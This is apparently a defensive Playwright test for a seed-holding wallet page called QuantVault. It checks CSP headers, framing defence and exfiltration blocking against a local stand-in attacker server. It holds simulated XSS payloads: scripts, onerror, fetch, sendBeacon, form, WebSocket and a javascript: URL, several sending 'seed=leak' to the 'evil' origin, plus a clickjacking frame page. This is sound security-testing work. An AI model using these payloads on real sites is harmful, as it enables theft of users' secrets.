// CSP / security-headers / embedding level: the seed lives in this page, so a
// future XSS sink must not be able to exfiltrate it, and the page must not be
// clickjackable inside a cross-origin frame (GitHub Pages cannot set
// X-Frame-Options / frame-ancestors headers, and meta frame-ancestors is
// ignored by spec, so framing defence has to be in-page).
// Localhost only (two ports = two origins), RPC stubbed, no spend.
import {chromium} from 'playwright-core';import fs from 'fs';import http from 'http';import crypto from 'crypto';
const html=fs.readFileSync(new URL('../index.html',import.meta.url),'utf8');
let pass=0,fail=0;const errs=[];
const check=(name,ok,detail='')=>{console.log(ok?'PASS':'FAIL',name,detail?'| '+detail:'');ok?pass++:fail++};

// Evil origin: counts every hit (exfil beacons land here) and serves the
// clickjack attacker page framing QuantVault cross-origin.
const hits=[];
let qvUrl='';
const evil=http.createServer((req,res)=>{
  hits.push(req.url);
  res.setHeader('access-control-allow-origin','*');
  if(req.url==='/attacker'){res.setHeader('content-type','text/html');
    res.end(`<!doctype html><title>Free OKB</title><h1>Claim</h1>
      <iframe src="${qvUrl}" width="900" height="700"></iframe>`);return}
  res.end('ok')});
await new Promise(r=>evil.listen(0,'127.0.0.1',r));
const evilBase=`http://127.0.0.1:${evil.address().port}`;

const srv=http.createServer((req,res)=>{res.setHeader('content-type','text/html');res.end(html)});
await new Promise(r=>srv.listen(0,'127.0.0.1',r));
qvUrl=`http://127.0.0.1:${srv.address().port}/`;

const exe=fs.readdirSync(process.env.HOME+'/.cache/ms-playwright').find(d=>d.startsWith('chromium-'));
const b=await chromium.launch({executablePath:`${process.env.HOME}/.cache/ms-playwright/${exe}/chrome-linux64/chrome`,
  args:['--no-sandbox']});
const settle=async p=>{await p.waitForFunction(()=>[...document.querySelectorAll('button')].every(x=>!x.disabled),{timeout:30000});await p.waitForTimeout(60)};

// 1. Static policy shape: CSP meta present, hashes match the exact inline
//    script/style bytes, connect-src pinned to the two RPCs, referrer off.
const csp=(html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]*)">/)||[])[1]||'';
const sha=s=>crypto.createHash('sha256').update(s).digest('base64');
const scriptBody=(html.match(/<script>([\s\S]*)<\/script>/)||[])[1]||'';
const styleBody=(html.match(/<style>([\s\S]*)<\/style>/)||[])[1]||'';
check('CSP meta present',!!csp,csp.slice(0,80));
check('script-src is exact bundle hash, no unsafe-inline/eval',
  csp.includes(`script-src 'sha256-${sha(scriptBody)}'`)&&!/script-src[^;]*(unsafe-inline|unsafe-eval)/.test(csp));
check('style-src is exact style hash, no unsafe-inline',
  csp.includes(`style-src 'sha256-${sha(styleBody)}'`)&&!/style-src[^;]*unsafe-inline/.test(csp));
check("default-src 'none'",/default-src 'none'/.test(csp));
check('connect-src pinned to the two X Layer RPCs only',
  /connect-src https:\/\/rpc\.xlayer\.tech https:\/\/xlayerrpc\.okx\.com(;|$)/.test(csp),csp.match(/connect-src[^;]*/)?.[0]||'none');
check("base-uri/form-action 'none'",/base-uri 'none'/.test(csp)&&/form-action 'none'/.test(csp));
check('referrer meta no-referrer',/<meta name="referrer" content="no-referrer">/.test(html));
// Anchor hrefs are navigation, not subresources (the #jsWarn bar links
// the repo for JS-off users; referrer is no-referrer). Everything that
// loads -- src= anywhere, href= on link/script/img/iframe -- stays local,
// and the only external anchor allowed is the QuantVault repo.
check('no external subresources in markup',
  !/src="https?:\/\//.test(html)&&
  !/<(link|script|img|iframe)\b[^>]*href="https?:\/\//.test(html)&&
  [...html.matchAll(/<a\b[^>]*href="(https?:\/\/[^"]*)"/g)]
    .every(m=>m[1]==='https://github.com/Gunpyr/quantvault'));

// 2. Live page under CSP: full flow still works, zero external requests,
//    injected payloads (simulating a future XSS sink) cannot execute/exfil.
const ctx=await b.newContext({permissions:['clipboard-read','clipboard-write']});
const p=await ctx.newPage();p.on('pageerror',e=>errs.push(e.message));
p.on('dialog',d=>d.accept());
const violations=[];
await p.exposeFunction('__cspViolation',v=>violations.push(v));
await p.addInitScript(()=>addEventListener('securitypolicyviolation',
  e=>window.__cspViolation(e.violatedDirective+' '+e.blockedURI)));
const external=[];
p.on('request',r=>{if(!r.url().startsWith(qvUrl)&&!r.url().startsWith('data:'))external.push(r.url())});
// Stub both RPCs at the network layer: connect-src must still allow them.
for(const rpc of ['https://rpc.xlayer.tech/**','https://xlayerrpc.okx.com/**'])
  await p.route(rpc,async route=>{
    const body=JSON.parse(route.request().postData());
    const result=body.method==='eth_chainId'?'0xc4':'0x'+'0'.repeat(63)+'1';
    await route.fulfill({contentType:'application/json',
      body:JSON.stringify({jsonrpc:'2.0',id:body.id,result})})});
await p.goto(qvUrl);
check('no external requests on load',external.length===0,external.join(','));
await p.click('#gen');await settle(p);
await p.fill('#text','csp level work');await p.click('#sign');await settle(p);
await p.click('#verify');await settle(p);
check('gen+sign+verify work under CSP',/VERIFIED/.test(await p.textContent('#verifyOut')));
await p.click('#onchain');await settle(p);
check('mainnet check reaches stubbed RPC under CSP (connect-src allows it)',
  /MAINNET VERIFIED/.test(await p.textContent('#verifyOut')),await p.textContent('#verifyOut'));
await p.click('#copySeed');await p.waitForTimeout(150);
check('copy seed still works under CSP',/copied/.test(await p.textContent('#idOutStatus')),
  await p.textContent('#idOutStatus'));

// Simulated XSS payloads: each tries to reach the evil origin or run code.
hits.length=0;
try{await p.evaluate(async evil=>{
  window.__pwned=[];
  const s=document.createElement('script');s.textContent="window.__pwned.push('inline-script')";document.body.append(s);
  const s2=document.createElement('script');s2.src=evil+'/script.js';document.body.append(s2);
  const img=document.createElement('img');img.src=evil+'/img?seed=leak';document.body.append(img);
  const d=document.createElement('div');d.innerHTML='<img src=x onerror="window.__pwned.push(\'onerror\')">';document.body.append(d);
  try{await fetch(evil+'/fetch?seed=leak')}catch{}
  try{navigator.sendBeacon(evil+'/beacon','seed')}catch{}
  const f=document.createElement('form');f.action=evil+'/form';f.method='POST';document.body.append(f);
  try{f.submit()}catch{}
  const o=document.createElement('object');o.data=evil+'/obj';document.body.append(o);
  const fr=document.createElement('iframe');fr.src=evil+'/frame';document.body.append(fr);
  try{new WebSocket(evil.replace('http','ws')+'/ws')}catch{}
  try{new Worker(URL.createObjectURL(new Blob(['1'])))}catch{}
  const a=document.createElement('a');a.href='javascript:window.__pwned.push("jsurl")';document.body.append(a);a.click();
  await new Promise(r=>setTimeout(r,600));
},evilBase)}catch{/* form payload navigated the page away: that itself is the bug */}
await p.waitForTimeout(400);
const pwned=p.url()===qvUrl?await p.evaluate(()=>window.__pwned||[]):['navigated-away'];
check('injected inline/external script + onerror + javascript: URL do not execute',
  pwned.length===0,pwned.join(','));
check('no exfil beacon reaches evil origin (img/fetch/beacon/form/object/frame/ws/worker)',
  hits.length===0,hits.join(','));
check('CSP violations were reported for the blocked payloads',violations.length>=4,
  violations.slice(0,6).join(' ; '));
check('page still on QuantVault after form payload',p.url()===qvUrl,p.url());
await ctx.close();

// 3. Clickjacking: cross-origin attacker frames the page; the framed copy
//    must refuse to operate (no Generate button to trick a click onto).
const ctx2=await b.newContext();
const p2=await ctx2.newPage();p2.on('pageerror',e=>errs.push('frame: '+e.message));
await p2.goto(evilBase+'/attacker');
await p2.waitForTimeout(800);
const frame=p2.frames().find(f=>f.url()===qvUrl);
check('attacker frame loaded QuantVault',!!frame);
if(frame){
  const framed=await frame.evaluate(()=>({
    gen:!!document.getElementById('gen'),
    text:document.body.innerText.slice(0,200)}));
  check('framed copy exposes no identity controls',!framed.gen,framed.text.replace(/\n/g,' '));
  check('framed copy explains itself',/frame/i.test(framed.text),framed.text.replace(/\n/g,' '));
}
await ctx2.close();

check('no pageerrors',errs.length===0,errs.join(' ; '));
console.log(`\nPASS ${pass} FAIL ${fail}`);
await b.close();srv.close();evil.close();
process.exit(fail?1:0);
